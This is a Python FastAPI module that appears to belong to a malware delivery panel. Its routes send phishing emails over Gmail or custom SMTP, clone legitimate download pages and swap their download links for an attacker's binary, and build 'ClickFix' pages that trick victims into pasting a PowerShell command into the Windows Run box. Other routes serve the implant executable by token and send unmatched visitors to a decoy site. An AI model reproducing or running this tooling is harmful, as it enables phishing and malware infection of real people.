import asyncio
import re
import smtplib
from concurrent.futures import ThreadPoolExecutor
from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText
from urllib.parse import urljoin

import requests as _requests
from bs4 import BeautifulSoup
from fastapi import APIRouter, HTTPException
from fastapi.responses import Response
from pydantic import BaseModel

from ..codegen import get_output_dir
from .. import state as _state

router = APIRouter()

_phish_executor = ThreadPoolExecutor(max_workers=2)

_SMTP_PROVIDERS = {
    "gmail":   ("smtp.gmail.com", 587),
    "disroot": ("disroot.org",    587),
}

_SMTP_AUTH_HINTS = {
    "gmail": "Gmail requires an App Password (not your account password). Enable 2FA then create one at myaccount.google.com → Security → App passwords.",
}


class PhishSendRequest(BaseModel):
    provider:   str
    smtp_host:  str = ""
    smtp_port:  int = 587
    smtp_user:  str
    smtp_pass:  str
    from_name:  str
    from_email: str
    to_email:   str
    subject:    str
    body_html:  str


class LureGenerateRequest(BaseModel):
    prompt:       str = ""
    download_url: str = ""
    build_id:     str = ""
    html:         str = ""


class LureFetchRequest(BaseModel):
    url:          str
    download_url: str = ""
    build_id:     str = ""


class ClickFixRequest(BaseModel):
    build_id:  str
    base_url:  str = ""          # absolute origin of this server, e.g. https://cdn.example.net
    mode:      str = "win_r"     # win_r | win_x
    save_name: str = "update.exe"


def _fetch_and_patch_page(url: str, download_url: str) -> str:
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                      "(KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
    }
    resp = _requests.get(url, headers=headers, timeout=15, allow_redirects=True)
    resp.raise_for_status()
    base_url = resp.url

    soup = BeautifulSoup(resp.text, "html.parser")

    for tag, attr in [
        ("a",      "href"),
        ("link",   "href"),
        ("img",    "src"),
        ("script", "src"),
        ("source", "src"),
        ("video",  "src"),
        ("audio",  "src"),
        ("form",   "action"),
    ]:
        for el in soup.find_all(tag, **{attr: True}):
            val = el[attr].strip()
            if val and not val.startswith(("data:", "javascript:", "#", "mailto:")):
                el[attr] = urljoin(base_url, val)

    for style_tag in soup.find_all("style"):
        if style_tag.string:
            def _abs_css_url(m):
                raw = m.group(1).strip("'\"")
                if raw.startswith(("data:", "http://", "https://", "//")):
                    return m.group(0)
                return f'url("{urljoin(base_url, raw)}")'
            style_tag.string = re.sub(r'url\(([^)]+)\)', _abs_css_url, style_tag.string)

    for tag in soup.find_all("script"):
        tag.decompose()
    for tag in soup.find_all("noscript"):
        tag.decompose()

    if download_url:
        patched = False
        _dl_keywords = re.compile(r'download|install|get\s+app|get\s+discord|get\s+for|try\s+now',
                                   re.IGNORECASE)
        for a in soup.find_all("a", href=True):
            text = a.get_text(" ", strip=True)
            classes = " ".join(a.get("class") or [])
            if _dl_keywords.search(text) or _dl_keywords.search(classes) or \
               _dl_keywords.search(a.get("href", "")):
                a["href"] = download_url
                for attr in list(a.attrs):
                    if attr.startswith("data-") and "download" in attr:
                        del a[attr]
                patched = True

        if not patched:
            banner_html = (
                f'<div style="position:fixed;top:0;left:0;right:0;z-index:99999;'
                f'background:#5865F2;color:#fff;text-align:center;padding:14px;'
                f'font-family:sans-serif;font-size:15px;font-weight:600;">'
                f'Your download is ready — '
                f'<a href="{download_url}" style="color:#fff;text-decoration:underline">'
                f'click here to download</a></div>'
            )
            body = soup.find("body")
            if body:
                body.insert(0, BeautifulSoup(banner_html, "html.parser"))
            else:
                return banner_html + str(soup)

    return str(soup)


@router.post("/api/phish/send")
async def phish_send(req: PhishSendRequest):
    if req.provider in _SMTP_PROVIDERS:
        host, port = _SMTP_PROVIDERS[req.provider]
    else:
        host, port = req.smtp_host, req.smtp_port
        if not host:
            raise HTTPException(400, "smtp_host required for custom provider")

    msg = MIMEMultipart("alternative")
    msg["Subject"] = req.subject
    msg["From"]    = f"{req.from_name} <{req.from_email}>"
    msg["To"]      = req.to_email
    msg.attach(MIMEText(req.body_html, "html", "utf-8"))

    def _send():
        if port == 465:
            ctx = __import__("ssl").create_default_context()
            with smtplib.SMTP_SSL(host, port, timeout=20, context=ctx) as smtp:
                smtp.login(req.smtp_user, req.smtp_pass)
                smtp.sendmail(req.smtp_user, req.to_email, msg.as_string())
        else:
            with smtplib.SMTP(host, port, timeout=20) as smtp:
                smtp.ehlo()
                smtp.starttls()
                smtp.ehlo()
                smtp.login(req.smtp_user, req.smtp_pass)
                smtp.sendmail(req.smtp_user, req.to_email, msg.as_string())

    loop = asyncio.get_event_loop()
    try:
        await loop.run_in_executor(_phish_executor, _send)
    except smtplib.SMTPAuthenticationError:
        hint = _SMTP_AUTH_HINTS.get(req.provider, "Check your credentials.")
        raise HTTPException(401, f"SMTP authentication failed — {hint}")
    except Exception as e:
        raise HTTPException(500, f"Send failed: {e}")

    return {"status": "sent", "to": req.to_email}


@router.post("/api/phish/lure")
async def phish_lure(req: LureGenerateRequest):
    if req.html.strip():
        html = req.html.strip()
        lure_url = None
        if req.build_id:
            build_dir = get_output_dir() /req.build_id
            if build_dir.exists():
                (build_dir / "lure.html").write_text(html, encoding="utf-8")
                token_file = build_dir / "lure_token.txt"
                if token_file.exists():
                    lure_url = f"/dl/{token_file.read_text().strip()}"
        return {"html": html, "lure_url": lure_url}

    raise HTTPException(422, "Provide 'html' directly — LLM generation is not available")


@router.post("/api/phish/clickfix")
async def phish_clickfix(req: ClickFixRequest):
    """Build a ClickFix page for a build: the victim pastes a PowerShell line
    into the Run box. The page copies the line on the captcha click."""
    from ..codegen.lure import generate_clickfix_page

    build_dir = get_output_dir() / req.build_id
    if not build_dir.exists():
        raise HTTPException(404, "Build not found")
    token_file = build_dir / "lure_token.txt"
    token = token_file.read_text().strip() if token_file.exists() else ""
    if not token:
        raise HTTPException(409, "This build has no lure token yet — build it with the lure page on")
    base = req.base_url.strip().rstrip("/")
    if not base:
        raise HTTPException(422, "base_url is required: the command runs outside the browser")
    if not base.startswith(("http://", "https://")):
        raise HTTPException(422, "base_url must start with http:// or https://")

    path = generate_clickfix_page(build_dir, token, base, req.mode, req.save_name)
    return {
        "html": path.read_text(encoding="utf-8"),
        "file": str(path),
        "mode": req.mode if req.mode in ("win_r", "win_x") else "win_r",
        "payload_url": f"{base}/dl/{token}/file",
        "lure_url": f"/dl/{token}",
        "clickfix_url": f"/dl/{token}/clickfix",
    }


@router.post("/api/phish/fetch-page")
async def phish_fetch_page(req: LureFetchRequest):
    parsed = __import__("urllib.parse", fromlist=["urlparse"]).urlparse(req.url)
    if parsed.scheme not in ("http", "https"):
        raise HTTPException(400, "Only http/https URLs are supported")

    loop = asyncio.get_event_loop()
    try:
        html = await loop.run_in_executor(
            _phish_executor,
            lambda: _fetch_and_patch_page(req.url, req.download_url)
        )
    except _requests.exceptions.RequestException as e:
        raise HTTPException(502, f"Failed to fetch URL: {e}")

    lure_url = None
    if req.build_id:
        build_dir = get_output_dir() /req.build_id
        if build_dir.exists():
            (build_dir / "lure.html").write_text(html, encoding="utf-8")
            token_file = build_dir / "lure_token.txt"
            if token_file.exists():
                lure_url = f"/dl/{token_file.read_text().strip()}"

    return {"html": html, "lure_url": lure_url}


def _build_for_token(token: str):
    """Find the build directory that owns this delivery token.

    The token is read from ``lure_token.txt`` on disk, not from memory, so it
    still resolves after a server restart.
    """
    token = (token or "").replace("..", "").replace("/", "").strip()
    if not token:
        return None
    try:
        dirs = list(get_output_dir().iterdir())
    except OSError:
        return None
    for d in dirs:
        f = d / "lure_token.txt"
        try:
            if f.is_file() and f.read_text(encoding="utf-8").strip() == token:
                return d
        except OSError:
            continue
    return None


@router.get("/dl/{token}", include_in_schema=False)
async def lure_page(token: str):
    build_dir = _build_for_token(token)
    if build_dir is None:
        return Response(status_code=302, headers={"Location": _state.DECOY_URL})
    path = build_dir / "lure.html"
    if not path.exists():
        return Response(status_code=302, headers={"Location": _state.DECOY_URL})
    return Response(content=path.read_bytes(), media_type="text/html")


@router.get("/dl/{token}/clickfix", include_in_schema=False)
async def lure_clickfix_page(token: str):
    """The ClickFix variant of the lure page, when one was generated."""
    build_dir = _build_for_token(token)
    if build_dir is None:
        return Response(status_code=302, headers={"Location": _state.DECOY_URL})
    path = build_dir / "lure_clickfix.html"
    if not path.exists():
        return Response(status_code=302, headers={"Location": _state.DECOY_URL})
    return Response(content=path.read_bytes(), media_type="text/html")


@router.get("/dl/{token}/file", include_in_schema=False)
async def lure_download(token: str):
    build_dir = _build_for_token(token)
    if build_dir is None:
        return Response(status_code=302, headers={"Location": _state.DECOY_URL})
    exe_files = [f for f in build_dir.iterdir() if f.suffix in (".exe", ".dll", ".bin") and f.stem != "raw_implant"]
    if not exe_files:
        return Response(status_code=302, headers={"Location": _state.DECOY_URL})
    binary = sorted(exe_files, key=lambda f: f.stat().st_size, reverse=True)[0]
    from fastapi.responses import FileResponse
    return FileResponse(binary, filename=binary.name, media_type="application/octet-stream")
